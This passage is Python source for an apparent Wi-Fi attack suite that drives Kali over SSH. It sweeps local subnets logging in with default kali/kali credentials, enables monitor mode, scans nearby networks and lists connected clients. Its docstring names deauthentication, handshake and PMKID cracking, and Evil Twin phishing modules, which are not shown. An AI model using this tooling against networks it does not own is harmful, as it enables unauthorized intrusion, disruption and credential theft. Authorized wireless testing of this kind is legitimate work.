# -*- coding: utf-8 -*-
"""
ACK - Kali Wi-Fi Attack Suite
Version 6.0.0

Windows 10/11 控制端 (Python 3.13)

架构：
Windows -> Paramiko SSH -> Kali Linux -> 无线网卡

流程：
1. SSH 账号密码登录 Kali
2. 检测 / 选择无线网卡
3. 开启监听模式 (airmon-ng)
4. 扫描附近 Wi-Fi (airodump-ng)
5. 选择目标并确认授权
6. 执行攻击模块

攻击模块：
A. 抓握手包 + 字典爆破 (airodump-ng + aireplay-ng + aircrack-ng)
B. PMKID 无客户端抓取 (hcxdumptool + hcxpcapngtool + hashcat)
C. 反认证断网攻击 (aireplay-ng -0 持续踢下线)
D. Evil Twin 钓鱼热点 (airbase-ng + dnsmasq + 假认证页面)

依赖的 Kali 工具（kali-tools-wireless 包内自带）：
aircrack-ng / airodump-ng / aireplay-ng / airmon-ng
hcxdumptool / hcxtools / hashcat / dnsmasq / iw

安全范围：
仅允许对自己拥有或已获得书面授权的网络执行攻击测试。
程序在首次攻击前强制要求确认授权。
"""

import os
import re
import sys
import json
import time
import shlex
import socket
import unicodedata

import paramiko

from datetime import datetime


APP_NAME = "ACK - Kali Wi-Fi Attack Suite"
VERSION = "6.0.0"

# Kali 上的工作目录，所有抓包 / 日志 / 脚本都放这里
WORK_DIR = "/tmp/ack"

# Kali 自带字典
WORDLIST = "/usr/share/wordlists/rockyou.txt"
WORDLIST_GZ = "/usr/share/wordlists/rockyou.txt.gz"

# VMware 里的 Kali 默认账号密码，直接写死，只需要输入 IP
KALI_HOST_HINT = "192.168.1.128"
KALI_PORT = 22
KALI_USER = "kali"
KALI_PASSWORD = "kali"

# 每次攻击前自动扫描的秒数
SCAN_SECONDS = 45

# =====================================================
# 全局状态
# =====================================================

ssh_client = None
ssh_connected = False
sudo_password = ""

ssh_config = {
    "host": "",
    "port": 22,
    "username": ""
}

interfaces = []
selected_interface = None

# 开启监听模式后的网卡名，例如 wlan0mon
monitor_interface = None

wifi_networks = []
selected_network = None

# 授权确认标记，未确认不允许执行任何攻击
target_authorized = False

# 攻击结果汇总，用于导出报告
attack_results = {}

# 后台任务：名称 -> pid
running_jobs = {}


# =====================================================
# 基础工具
# =====================================================

def clear():
    os.system("cls")


def pause():
    input("\n按 Enter 继续...")


def now():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def log(message):
    print(f"[{now()}] {message}")


def header():
    print("=" * 70)
    print(f"       {APP_NAME}")
    print(f"                   Version {VERSION}")
    print("=" * 70)


def q(value):
    """POSIX 安全引用，避免 SSID 里的空格 / 特殊字符破坏命令。"""
    return shlex.quote(str(value))


# =====================================================
# 表格渲染（按显示宽度对齐，兼容中文）
# =====================================================

def text_width(text):
    """按终端显示宽度计算，中文算 2 个字符宽。"""

    width = 0
    for ch in str(text):
        width += 2 if unicodedata.east_asian_width(ch) in ("W", "F") else 1
    return width


def clip_text(text, limit):
    """按显示宽度截断，超出补省略号。"""

    result = ""
    width = 0
    for ch in str(text):
        char_width = 2 if unicodedata.east_asian_width(ch) in ("W", "F") else 1
        if width + char_width > limit:
            return result + "…"
        result += ch
        width += char_width
    return result


def pad_text(text, width, align="<"):

    text = str(text)
    space = max(0, width - text_width(text))

    if align == ">":
        return " " * space + text
    if align == "^":
        left = space // 2
        return " " * left + text + " " * (space - left)
    return text + " " * space


def render_table(headers, rows, aligns=None, indent="  "):

    columns = len(headers)
    aligns = aligns or ["<"] * columns

    widths = [text_width(h) for h in headers]
    for row in rows:
        for index in range(columns):
            widths[index] = max(widths[index], text_width(row[index]))

    bar = "─"
    top = indent + "┌" + "┬".join(bar * (w + 2) for w in widths) + "┐"
    mid = indent + "├" + "┼".join(bar * (w + 2) for w in widths) + "┤"
    bottom = indent + "└" + "┴".join(bar * (w + 2) for w in widths) + "┘"

    def line(cells):
        return indent + "│ " + " │ ".join(
            pad_text(cells[i], widths[i], aligns[i])
            for i in range(columns)
        ) + " │"

    print(top)
    print(line(headers))
    print(mid)
    for row in rows:
        print(line(row))
    print(bottom)


def band_of(channel):
    """根据信道号判断频段。"""

    try:
        ch = int(str(channel).strip())
    except (TypeError, ValueError):
        return "?"

    if 1 <= ch <= 14:
        return "2.4G"
    if 32 <= ch <= 196:
        return "5G"
    return "?"


# =====================================================
# 授权确认
# =====================================================

AUTH_NOTICE = """
==============================================================
                      授 权 声 明
==============================================================
本程序会对目标 Wi-Fi 执行主动攻击测试，包括：
  1. 反认证（把客户端强行踢下线）
  2. 伪造同名热点（Evil Twin）
  3. 抓取 WPA 握手包 / PMKID 并尝试爆破

仅在以下情况使用：
  * 目标网络是你自己的设备
  * 你有该网络所有者签署的书面授权
  * 你有合法授权的渗透测试项目范围

未经授权攻击他人 Wi-Fi 在《网络安全法》《刑法》285/286 条
下属于违法行为，可能承担刑事责任。
==============================================================
"""


def confirm_authorized():
    """一次确认即可，同一目标不重复询问。"""

    global target_authorized

    if target_authorized:
        return True

    if not selected_network:
        print("  请先选择目标。")
        return False

    print("\n  [仅限自有网络或已获书面授权的测试范围]")
    answer = input(
        f"  确认攻击「{selected_network['ssid']}」？(y/N)："
    ).strip().lower()

    if answer not in ("y", "yes"):
        print("  已取消。")
        target_authorized = False
        return False

    target_authorized = True
    return True


def require_authorized():
    """所有攻击入口统一校验。"""

    if not ssh_connected:
        print("请先连接 Kali。")
        return False

    if not monitor_interface:
        print("监听网卡未就绪。")
        return False

    if not selected_network:
        print("请先选择 Wi-Fi 目标。")
        return False

    if not target_authorized:
        print("目标尚未确认授权。")
        return False

    return True


# =====================================================
# SSH 连接模块
# =====================================================

def detect_vmnet_subnet():
    """自动探测本机所有虚拟网卡网段（VMware / VirtualBox / Hyper-V）。

    返回所有候选网段列表，不再只认 VMnet8。
    兼容不同用户的 VMware 网段（192.168.199.x / 192.168.88.x / 10.x 等）
    以及 VirtualBox（vboxnet0 / VirtualBox Host-Only Network）。
    """

    import subprocess

    try:
        out = subprocess.check_output(
            ["ipconfig"], text=True, encoding="gbk", errors="ignore"
        )
    except Exception as exc:
        print(f"  [调试] ipconfig 读取失败：{exc}")
        return []

    out_lines = out.splitlines()
    subnets = []

    # 虚拟网卡关键字（兼容中英文）
    vm_keywords = ["VMnet", "VirtualBox", "vboxnet", "Hyper-V", "Host-Only", "NAT"]

    for i, line in enumerate(out_lines):
        upper = line.upper()
        if any(k.upper() in upper for k in vm_keywords):
            # 从标题往下找 IPv4
            for j in range(i, min(i + 10, len(out_lines))):
                m = re.search(
                    r"IPv4[^\d]*(\d+)\.(\d+)\.(\d+)\.(\d+)",
                    out_lines[j]
                )
                if m:
                    a, b, c, _ = m.groups()
                    subnet = f"{a}.{b}.{c}"
                    if subnet not in subnets:
                        subnets.append(subnet)
                    break

    # 如果没找到虚拟网卡，回退：用所有网卡的网段（私网范围）
    if not subnets:
        for line in out_lines:
            m = re.search(
                r"IPv4[^\d]*(\d+)\.(\d+)\.(\d+)\.(\d+)",
                line
            )
            if m:
                a, b, c, _ = m.groups()
                subnet = f"{a}.{b}.{c}"
                if a in ("192", "10", "172") and subnet not in subnets:
                    subnets.append(subnet)

    return subnets


def discover_kali_host():
    """自动探测本机所有虚拟网卡网段内运行着 SSH 的 Kali 虚拟机。"""

    import socket
    from concurrent.futures import ThreadPoolExecutor

    subnets = detect_vmnet_subnet()

    if not subnets:
        print("  未检测到任何虚拟网卡网段。")
        print("  请确认 Kali 已用 NAT / 桥接模式开机。")
        return None

    print(f"  检测到候选网段：{', '.join(s + '.x' for s in subnets)}")
    print("  正在自动扫描这些网段内的 Kali（22 端口）...")

    # 一步到位：扫到 22 端口的同时直接试 kali/kali 登录
    found = []

    def probe(ip):
        import socket as _sock
        try:
            sock = _sock.create_connection((ip, 22), timeout=0.8)
            sock.close()
        except OSError:
            return None

        # 端口开着，立刻试登录
        try:
            test = paramiko.SSHClient()
            test.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            test.connect(
                hostname=ip, port=22,
                username=KALI_USER, password=KALI_PASSWORD,
                timeout=8, banner_timeout=8, auth_timeout=8,
                look_for_keys=False, allow_agent=False
            )
            _stdin, _stdout, _stderr = test.exec_command("whoami", timeout=5)
            user = _stdout.read().decode().strip()
            test.close()

            if user == KALI_USER:
                return ip
        except Exception:
            return None

        return None

    # 把所有候选网段合并成一个 IP 列表
    candidates = []
    for subnet in subnets:
        candidates.extend([f"{subnet}.{i}" for i in range(1, 255)])

    with ThreadPoolExecutor(max_workers=32) as pool:
        for result in pool.map(probe, candidates):
            if result and result not in found:
                found.append(result)

    if not found:
        print("  所有候选网段都没找到用 kali/kali 登录成功的主机。")
        return None

    print(f"  已识别 Kali：{found[0]}")
    return found[0]


def connect_kali():
    global ssh_client, ssh_connected, sudo_password

    print("\n========== SSH 连接 Kali（VMware）==========\n")
    print(f"账号已写死：{KALI_USER} / {KALI_PASSWORD}，端口 {KALI_PORT}\n")

    # 先自动探测，探测不到再问用户
    host = None

    print("  [1] 自动探测本机 VMware 网段里的 Kali（推荐）")
    print(f"  [2] 手动输入地址（如 {KALI_HOST_HINT}）")

    mode = input("\n  选择 [1]：").strip()

    if mode == "2":
        host = input(f"  Kali 地址：").strip()
    else:
        host = discover_kali_host()
        if not host:
            retry = input("\n  自动探测失败，是否手动输入地址？(y/n)：").strip().lower()
            if retry == "y":
                host = input(f"  Kali 地址：").strip()

    if not host:
        print("地址不能为空。")
        return False

    port = KALI_PORT
    username = KALI_USER
    password = KALI_PASSWORD

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    print(f"\n正在连接 {username}@{host}:{port}，请稍候...\n")

    try:
        client.connect(
            hostname=host,
            port=port,
            username=username,
            password=password,
            timeout=10,
            banner_timeout=10,
            auth_timeout=10,
            look_for_keys=False,
            allow_agent=False,
            compress=True
        )

        transport = client.get_transport()
        if transport is None or not transport.is_active():
            raise paramiko.SSHException("SSH Transport 未正常启动。")

        ssh_client = client
        ssh_connected = True
        sudo_password = password

        ssh_config["host"] = host
        ssh_config["port"] = port
        ssh_config["username"] = username

        print("[成功] SSH 登录成功！")

        _, output, _ = execute_remote("hostname; whoami; uname -r")
        print("\n========== Kali 信息 ==========\n")
        print(output.strip())

        _, out, _ = execute_remote("id -u", True)
        if out.strip() != "0":
            print("\n[提示] sudo 验证失败，攻击模块可能无法执行。")
            print(f"       请确认 Kali 用户 {KALI_USER} 的密码确实是 {KALI_PASSWORD}。")

        execute_remote(f"mkdir -p {WORK_DIR}/logs {WORK_DIR}/hs "
                       f"{WORK_DIR}/pmkid {WORK_DIR}/evil")

        return True

    except paramiko.AuthenticationException:
        print(f"[失败] 账号密码被拒绝（当前写死为 {KALI_USER}/{KALI_PASSWORD}）。")
        print("       如果改过 Kali 密码，请修改脚本顶部的 KALI_USER / KALI_PASSWORD。")
    except paramiko.SSHException as exc:
        print("[失败] SSH 错误：", exc)
    except socket.timeout:
        print("[失败] SSH 连接超时。")
        print("       请确认 Kali 已开机、IP 正确、SSH 服务已启动（systemctl start ssh）。")
        print("       若开了代理 / VPN 的 TUN 模式，请把该网段改成直连，或管理员执行：")
        print("       route add 192.168.199.0 mask 255.255.255.0 192.168.199.1 -p")
    except OSError as exc:
        print("[失败] 网络连接错误：", exc)
        print("       请确认 Windows 与 Kali 能互相 ping 通（VMware 建议 NAT 或桥接）。")
    except Exception as exc:
        print("[失败] 连接异常：", exc)

    try:
        client.close()
    except Exception:
        pass

    ssh_client = None
    ssh_connected = False
    sudo_password = ""

    return False


def execute_remote(command, use_sudo=False, timeout=60):
    """在 Kali 上执行命令，返回 (退出码, 标准输出, 标准错误)。"""

    if not ssh_connected or ssh_client is None:
        return 1, "", "尚未连接 Kali。"

    try:
        transport = ssh_client.get_transport()
        if transport is None or not transport.is_active():
            return 1, "", "SSH 连接已断开。"

        if use_sudo:
            if not sudo_password:
                return 1, "", "缺少 sudo 密码。"
            command = "sudo -S -p '' bash -c " + q(command)

        stdin, stdout, stderr = ssh_client.exec_command(command, timeout=timeout)

        if use_sudo:
            stdin.write(sudo_password + "\n")
            stdin.flush()
            stdin.close()

        out = stdout.read().decode("utf-8", errors="replace")
        err = stderr.read().decode("utf-8", errors="replace")
        code = stdout.channel.recv_exit_status()

        # sudo 的密码提示会被打到 stderr，过滤掉噪音
        err = "\n".join(
            line for line in err.splitlines()
            if "password for" not in line.lower()
        ).strip()

        return code, out, err

    except Exception as exc:
        return 1, "", f"远程执行失败：{exc}"


def remote(command, timeout=60):
    """兼容旧调用方式，返回 (rc, output, error)。"""

    return execute_remote(command, False, timeout)


def remote_root(command, timeout=60):
    """以 root 身份执行并合并输出，返回 (rc, 合并文本)。"""

    rc, out, err = execute_remote(command, True, timeout)
    text = (out + err).strip()
    return rc, text


# =====================================================
# 后台任务管理
# =====================================================

def start_job(name, command, use_sudo=True):
    """在 Kali 后台启动任务，返回 pid 或 None。"""

    global running_jobs

    log_path = f"{WORK_DIR}/logs/{name}.log"

    wrapped = (
        f"nohup bash -c {q(command)} "
        f"> {log_path} 2>&1 & echo $!"
    )

    rc, out, err = execute_remote(wrapped, use_sudo, timeout=20)

    pid = out.strip().splitlines()[-1].strip() if out.strip() else ""

    if rc != 0 or not pid.isdigit():
        print(f"[失败] 启动后台任务 {name} 失败：{err or out}")
        return None

    running_jobs[name] = pid
    log(f"后台任务已启动：{name} (PID {pid})")

    return pid


def job_alive(name):
    pid = running_jobs.get(name)
    if not pid:
        return False
    rc, out, _ = execute_remote(f"ps -p {pid} -o pid= ")
    return out.strip() == pid


def stop_job(name, quiet=False):
    """停止后台任务，并清理它可能残留的子进程。"""

    pid = running_jobs.pop(name, None)
    if not pid:
        return

    execute_remote(
        f"pkill -TERM -P {pid} 2>/dev/null; "
        f"kill -TERM {pid} 2>/dev/null; "
        f"sleep 1; "
        f"pkill -KILL -P {pid} 2>/dev/null; "
        f"kill -9 {pid} 2>/dev/null; true",
        True, timeout=25
    )

    if not quiet:
        log(f"后台任务已停止：{name}")


def stop_all_jobs():
    for name in list(running_jobs.keys()):
        stop_job(name, quiet=True)


def read_job_log(name, tail=40):
    rc, out, _ = execute_remote(f"tail -n {tail} {WORK_DIR}/logs/{name}.log")
    return out.strip()


# =====================================================
# 断线清理
# =====================================================

def disconnect_kali():
    global ssh_client, ssh_connected, sudo_password
    global selected_interface, monitor_interface, selected_network
    global target_authorized

    if ssh_connected:
        stop_all_jobs()
        stop_monitor_mode(quiet=True)

    if ssh_client:
        try:
            ssh_client.close()
        except Exception:
            pass

    ssh_client = None
    ssh_connected = False
    sudo_password = ""

    selected_interface = None
    monitor_interface = None
    selected_network = None
    target_authorized = False

    interfaces.clear()
    wifi_networks.clear()

    print("\nSSH 已断开。")


# =====================================================
# 无线网卡检测
# =====================================================

def parse_iw_interfaces(output):

    result = []
    current = None
    current_phy = ""

    for line in output.splitlines():

        line = line.strip()

        if line.startswith("phy#"):
            current_phy = "phy" + line.split("#", 1)[1]
            continue

        if line.startswith("Interface "):
            current = {
                "name": line.split(None, 1)[1],
                "type": "unknown",
                "phy": current_phy,
                "channel": ""
            }
            result.append(current)

        elif current and line.startswith("type "):
            current["type"] = line.split(None, 1)[1]

        elif current and line.startswith("channel "):
            # channel 12 (2467 MHz), width: 20 MHz ... -> 只取信道号
            rest = line.split(None, 1)[1]
            current["channel"] = rest.split("(", 1)[0].strip()

        elif current and line.startswith("wiphy "):
            current["phy"] = "phy" + line.split(None, 1)[1]

    return result


def detect_adapter_kind():
    """识别每张网卡是 USB 外接还是内置/虚拟，并读取驱动名。"""

    cmd = (
        "for i in /sys/class/net/*; do "
        "n=$(basename $i); "
        "[ -e $i/phy80211 ] || continue; "
        "dev=$(readlink -f $i/device 2>/dev/null); "
        "drv=$(basename $(readlink -f $i/device/driver 2>/dev/null) "
        "2>/dev/null); "
        "case \"$dev\" in *usb*) k=USB外接 ;; *) k=内置/虚拟 ;; esac; "
        "echo \"$n|$k|$drv\"; "
        "done"
    )

    rc, out, _ = execute_remote(cmd)

    info = {}
    for line in out.splitlines():
        parts = line.strip().split("|")
        if len(parts) == 3 and parts[0]:
            info[parts[0]] = {"kind": parts[1], "driver": parts[2]}

    return info


def list_interfaces():

    global interfaces

    if not ssh_connected:
        print("请先连接 Kali。")
        return

    rc, output, error = remote("iw dev")

    if rc != 0:
        print("读取无线网卡失败：")
        print(error or output)
        print("\n请确认已安装 iw（apt install iw）。")
        return

    interfaces = parse_iw_interfaces(output)

    kind_info = detect_adapter_kind()

    for item in interfaces:
        extra = kind_info.get(item["name"], {})
        item["kind"] = extra.get("kind", "未知")
        item["driver"] = extra.get("driver", "")

    print("\n========== Kali 无线网卡 ==========\n")

    if not interfaces:
        print("未发现无线网卡。")
        print("请检查 USB 无线网卡是否已插到 Kali（虚拟机需先在设置里直通 USB）。")
        return

    rows = []
    for index, item in enumerate(interfaces, 1):
        rows.append([
            str(index),
            item["name"],
            item["kind"],
            item["type"],
            item["driver"] or "-",
            item["phy"] or "-",
            item["channel"] or "-"
        ])

    render_table(
        ["序号", "网卡", "来源", "类型", "驱动", "PHY", "信道"],
        rows,
        [">", "<", "^", "^", "<", "^", "^"]
    )

    if not any(x["kind"] == "USB外接" for x in interfaces):
        print("\n[提示] 未检测到 USB 外接网卡。")
        print("本工具应使用 Kali 外接的 USB 无线网卡，请先插好网卡并确认已直通。")


# =====================================================
# 监听模式
# =====================================================

def detect_monitor_interface():

    global monitor_interface

    rc, output, error = remote("iw dev")
    if rc != 0:
        return None

    for item in parse_iw_interfaces(output):
        if item["type"] == "monitor":
            monitor_interface = item["name"]
            return monitor_interface

    return None


def stop_monitor_mode(quiet=False, restore_network=True):

    global monitor_interface, selected_interface

    if not ssh_connected or not monitor_interface:
        monitor_interface = None
        return

    execute_remote(f"airmon-ng stop {monitor_interface}", True, timeout=60)

    if restore_network:
        execute_remote("systemctl start NetworkManager 2>/dev/null; "
                       "systemctl start wpa_supplicant 2>/dev/null",
                       True, timeout=30)

    if not quiet:
        log(f"监听模式已关闭：{monitor_interface}")

    if selected_interface == monitor_interface:
        selected_interface = monitor_interface[:-3]

    monitor_interface = None


def start_monitor_mode():

    global monitor_interface, selected_interface

    if not ssh_connected:
        print("请先连接 Kali。")
        return

    if monitor_interface:
        print(f"监听网卡已存在：{monitor_interface}")
        return

    existing = detect_monitor_interface()
    if existing:
        print(f"[提示] 已检测到监听网卡：{existing}")
        return

    if not selected_interface:
        print("未选择无线网卡。")
        return

    name = selected_interface

    _, live, _ = execute_remote("iw dev")
    live_names = [x["name"] for x in parse_iw_interfaces(live)]

    if name not in live_names:
        base = [n for n in live_names if not n.endswith("mon")]
        if base:
            name = base[0]
            selected_interface = name
        else:
            print(f"\n[失败] 找不到无线网卡 {name}，请重新插拔 USB 网卡。")
            return

    kind = ""
    for item in interfaces:
        if item["name"] == name:
            kind = item.get("kind", "")
            break

    if kind and kind != "USB外接":
        print(f"\n[提示] {name} 是「{kind}」网卡。")
        print("本工具的约定是使用 Kali 外接的 USB 无线网卡，请确认选择正确。")

    # 只停 wpa_supplicant，保留 NetworkManager：
    # airmon-ng check kill 会连 NetworkManager 一起杀，
    # eth0 的 DHCP 客户端随之退出，可能把 SSH 通道也搞断。
    print("\n正在关闭可能干扰扫描的进程（wpa_supplicant，保留有线网络）...")
    execute_remote("systemctl stop wpa_supplicant 2>/dev/null; "
                   "pkill wpa_supplicant 2>/dev/null", True, timeout=60)

    print(f"正在让 {name} 进入监听模式...\n")

    rc, out, err = execute_remote(f"airmon-ng start {name}", True, timeout=60)
    print((out + err).strip())

    found = detect_monitor_interface()

    if not found:
        print("\n[失败] 未能创建监听网卡。")
        print("常见原因：")
        print("  1. USB 网卡芯片不支持监听模式（需 Atheros / RTL8812AU 等）")
        print("  2. 网卡被占用，请执行 airmon-ng check kill")
        print("  3. 虚拟机未把 USB 网卡直通给 Kali，或需要重新插拔")
        return

    monitor_interface = found

    print(f"\n[成功] 监听网卡：{monitor_interface}")

    rc, out = remote_root(f"iw dev {monitor_interface} info")
    print("\n" + out)


# =====================================================
# Wi-Fi 扫描
# =====================================================

def parse_airodump_csv(text):
    """解析 airodump-ng 输出的 CSV，提取 AP 列表。"""

    networks = []
    in_station_section = False

    for raw in text.splitlines():

        line = raw.strip()

        if not line:
            continue

        if line.startswith("BSSID,"):
            continue

        if line.startswith("Station MAC"):
            in_station_section = True
            continue

        if in_station_section:
            continue

        parts = [p.strip() for p in line.split(",")]

        if len(parts) < 14:
            continue

        bssid = parts[0]
        if bssid.count(":") != 5:
            continue

        essid = parts[13].strip().strip('"').strip()

        if not essid.strip(" ,"):
            essid = "<隐藏网络>"

        networks.append({
            "ssid": essid or "<隐藏网络>",
            "bssid": bssid.upper(),
            "channel": parts[3] or "?",
            "band": band_of(parts[3]),
            "security": parts[5] or "OPEN",
            "cipher": parts[6] or "",
            "auth": parts[7] or "",
            "signal": parts[8] or "",
            "beacons": parts[9] or "",
            "clients": "0"
        })

    return networks


def count_clients(text, bssid):
    """统计 CSV 中关联到该 BSSID 的客户端数量。"""

    total = 0
    in_station = False

    for raw in text.splitlines():

        line = raw.strip()

        if line.startswith("Station MAC"):
            in_station = True
            continue

        if not in_station or not line:
            continue

        parts = [p.strip() for p in line.split(",")]

        if len(parts) < 6:
            continue

        if parts[5].upper() == bssid.upper():
            total += 1

    return total


def list_clients(bssid, duration=8):
    """扫描并列出目标网络下真实在线的客户端 MAC 列表。"""

    mon = monitor_interface
    if not mon:
        print("  [错误] 没有监听网卡。")
        return []

    channel = selected_network.get("channel", "6")

    rc, out = remote_root(
        f"airodump-ng -c {channel} --bssid {bssid} "
        f"--output-format csv -w {WORK_DIR}/clients_{bssid.replace(':', '')} "
        f"--write-interval 1 {mon} & "
        f"PID=$!; sleep {duration}; kill $PID 2>/dev/null; wait $PID 2>/dev/null; "
        f"cat {WORK_DIR}/clients_{bssid.replace(':', '')}-01.csv 2>/dev/null"
    )

    clients = []
    in_station = False

    for raw in (out or "").splitlines():

        line = raw.strip()

        if line.startswith("Station MAC"):
            in_station = True
            continue

        if not in_station or not line:
            continue

        parts = [p.strip() for p in line.split(",")]

        if len(parts) < 6:
            continue

        if parts[5].upper() == bssid.upper():
            clients.append(parts[0])

    # 清理临时文件
    remote_root(f"rm -f {WORK_DIR}/clients_{bssid.replace(':', '')}*")

    return clients


def show_clients():
    """菜单入口：显示目标网络下的在线客户端列表。"""

    if not ensure_ssh():
        return

    if not selected_network:
        print("  请先选择目标网络。")
        return

    target = selected_network
    bssid = target["bssid"]

    print(f"\n  正在扫描 {target['ssid']} 下的客户端（8 秒）...")

    clients = list_clients(bssid)

    if not clients:
        print("\n  未发现在线客户端。")
        print("  可能原因：")
        print("  1. 目标当前确实没有设备连接")
        print("  2. 信号太弱，客户端管理帧收不到")
        print("  3. 再试一次，等 10 秒")
        return

    rows = [[i + 1, mac] for i, mac in enumerate(clients)]
    print(f"\n  发现 {len(clients)} 个在线客户端：\n")
    render_table(["序号", "客户端 MAC"], rows, ["<", "<"])

    # 自动更新到目标信息
    target["clients"] = str(len(clients))
    target["client_macs"] = clients


def recover_wireless():
    """网卡卡死（一个 AP 都收不到）时自动重载驱动并重建监听网卡。"""

    global monitor_interface, selected_interface

    if not selected_interface:
        return False

    driver = ""

    for item in interfaces:
        if item["name"].replace("mon", "") == selected_interface:
            driver = item.get("driver", "")
            break

    print("\n  [自愈] 一个 AP 都没收到，正在重载无线驱动 ...")

    if monitor_interface:
        remote_root(f"airmon-ng stop {monitor_interface}")
        monitor_interface = None

    if driver:
        remote_root(f"modprobe -r {driver}; sleep 2; modprobe {driver}")

    time.sleep(4)

    # 驱动重载后网卡名可能回到 wlan0
    _, out, _ = execute_remote("iw dev")
    names = [x["name"] for x in parse_iw_interfaces(out)]

    if names and selected_interface not in names:
        base = [n for n in names if not n.endswith("mon")]
        selected_interface = base[0] if base else names[0]

    return ensure_adapter_and_monitor()


def merge_scan_results(fresh):
    """按 BSSID 合并多轮扫描结果，避免换一轮就丢掉之前扫到的 AP。"""

    merged = {x["bssid"]: x for x in wifi_networks}

    for item in fresh:
        merged[item["bssid"]] = item

    result = list(merged.values())

    def sig(item):
        try:
            return int(item["signal"])
        except (TypeError, ValueError):
            return -99

    result.sort(key=sig, reverse=True)
    return result


def scan_wifi(duration=25, band="abg", auto_recover=True, merge=True):

    global wifi_networks, selected_network

    if not ssh_connected:
        print("请先连接 Kali。")
        return

    if not monitor_interface:
        print("监听网卡未就绪。")
        return

    band_name = {"abg": "2.4G+5G", "bg": "2.4G", "a": "5G"}.get(band, band)

    print(f"\n正在扫描 {band_name}，持续 {duration} 秒..."
          f"（网卡 {monitor_interface}）")

    prefix = f"{WORK_DIR}/scan"

    execute_remote("pkill -f airodump-ng", True, timeout=15)
    execute_remote(f"rm -f {prefix}-*.csv {prefix}-*.cap", True, timeout=20)

    cmd = (f"cd {WORK_DIR} && timeout -s INT {duration} "
           f"airodump-ng --band {band} --write-interval 5 --output-format csv "
           f"-w scan {monitor_interface}")

    print("  扫描中，请稍候（期间不要关闭窗口）...", flush=True)

    _, out, err = execute_remote(cmd, True, timeout=duration + 30)

    print("  扫描完成。")

    # 修复：airodump-ng 每 5 秒写一次 CSV，文件名为 scan-01.csv, scan-02.csv...
    # 被 SIGINT 终止时最后一个文件可能不完整，所以读所有 CSV 文件合并解析
    _, all_csv, _ = execute_remote(f"cat {prefix}-*.csv 2>/dev/null", timeout=15)
    # 也读单独的 01.csv 作为兜底
    _, csv_01, _ = execute_remote(f"cat {prefix}-01.csv 2>/dev/null", timeout=10)
    csv_text = all_csv or csv_01 or ""

    fresh = parse_airodump_csv(csv_text)

    for item in fresh:
        item["clients"] = str(count_clients(csv_text or "", item["bssid"]))

    previous = len(wifi_networks)
    wifi_networks = merge_scan_results(fresh) if merge else fresh

    selected_network = None

    if fresh:
        print(f"  本轮发现 {len(fresh)} 个，合并后共 {len(wifi_networks)} 个"
              f"（新增 {len(wifi_networks) - previous} 个）。")
        show_wifi_list()
        return

    # 一个都没扫到：先自愈再重扫一次
    if auto_recover:
        if recover_wireless():
            scan_wifi(duration, band, auto_recover=False, merge=merge)
            return

    print("\n  扫描失败，未获取到任何 Wi-Fi。")
    if err or out:
        print((err or out)[-600:])
    print("\n  请确认：")
    print("   1. USB 网卡已直通并且处于监听模式")
    print("   2. 附近确实有 Wi-Fi 信号")
    print("   3. 必要时拔插一次 USB 网卡")


def deep_scan():
    """分频段各扫一轮，每个信道停留机会更多，覆盖比双频混扫完整。"""

    print("\n========== 深度扫描 ==========")
    print("分两轮：先 2.4G 30 秒，再 5G 40 秒，结果自动合并。")

    scan_wifi(30, band="bg")
    scan_wifi(40, band="a")

    print("\n  深度扫描结束。若仍找不到目标，可以：")
    print("   1. 再跑一次深度扫描（结果会继续合并）")
    print("   2. 靠近目标 AP 后重扫")
    print("   3. 隐藏网络需要等它的客户端上线才会显示名字")


def show_wifi_list():

    print("\n========== Wi-Fi 扫描结果 ==========\n")

    if not wifi_networks:
        print("没有扫描结果。")
        return

    rows = []

    for index, item in enumerate(wifi_networks, 1):

        ssid = clip_text(item["ssid"], 26)

        security = item["security"]
        if len(security) > 12:
            security = security[:12]

        rows.append([
            str(index),
            ssid,
            item["band"],
            item["channel"],
            item["signal"] or "?",
            security,
            item["clients"]
        ])

    render_table(
        ["序号", "SSID", "频段", "信道", "信号", "加密", "客户端"],
        rows,
        [">", "^", "^", "^", ">", "<", "^"]
    )

    band_24 = sum(1 for x in wifi_networks if x["band"] == "2.4G")
    band_5 = sum(1 for x in wifi_networks if x["band"] == "5G")

    print(f"\n  共 {len(wifi_networks)} 个 BSS ｜ 2.4G：{band_24} 个 ｜ 5G：{band_5} 个")


# =====================================================
# 一键准备：网卡 -> 监听 -> 扫描 -> 选目标 -> 授权
# =====================================================

def lock_channel(channel, verify=True, retries=3):
    """把监听网卡锁定到目标信道，deauth / 抓包必须同信道。

    不同网卡/驱动对 `iw set channel` 的响应不一致，有些会静默失败
    或被驱动改回原信道。这里下发后必须回读实际信道，一致才算成功；
    不一致时重试，全部失败才返回 False。
    """

    if not monitor_interface:
        return False

    channel = str(channel).strip()
    mon = monitor_interface

    for attempt in range(1, max(1, int(retries)) + 1):
        rc, out = remote_root(f"iw dev {mon} set channel {channel}")

        if verify:
            rc2, actual = remote_root(
                f"iw dev {mon} info 2>&1 | grep -oE 'channel [0-9]+' | head -1"
            )
            m = re.search(r"channel\s+(\d+)", actual or "")
            actual_ch = m.group(1) if m else ""

            if actual_ch == channel:
                return True

            print(f"  [警告] 第 {attempt}/{retries} 次锁信道 {channel} 未生效"
                  f"（实际: {actual_ch or '未知'}），重试中...")
            remote_root(f"iw dev {mon} set channel 1 2>/dev/null")
            time.sleep(1)
            continue

        if rc == 0:
            return True

        print(f"  [警告] 锁定信道 {channel} 失败：{out.strip()[:120]}")
        time.sleep(1)

    return False


def ensure_work_dir():
    """确保 Kali 端工作目录存在。

    WORK_DIR 默认在 /tmp 下，Kali 重启后会被清空。
    原程序只在 SSH 连接成功那一刻建目录，之后重启就会 fopen failed。
    这里改成幂等函数，任何远程写文件前都可以安全调用。
    """

    if not ssh_connected:
        return False

    rc, out, err = execute_remote(
        f"mkdir -p {WORK_DIR}/logs {WORK_DIR}/hs {WORK_DIR}/pmkid {WORK_DIR}/evil",
        True, timeout=15
    )
    return rc == 0


def auto_select_adapter():
    """默认自动选中 USB 外接网卡。"""

    global selected_interface, monitor_interface

    list_interfaces()

    if not interfaces:
        return False

    usb = [x for x in interfaces if x["kind"] == "USB外接"]
    chosen = usb[0] if usb else interfaces[0]

    # 如果只看到 xxxxmon，就用它的物理网卡名
    name = chosen["name"]
    if name.endswith("mon"):
        name = name[:-3]

    selected_interface = name
    monitor_interface = None

    print(f"\n  默认网卡：{selected_interface}"
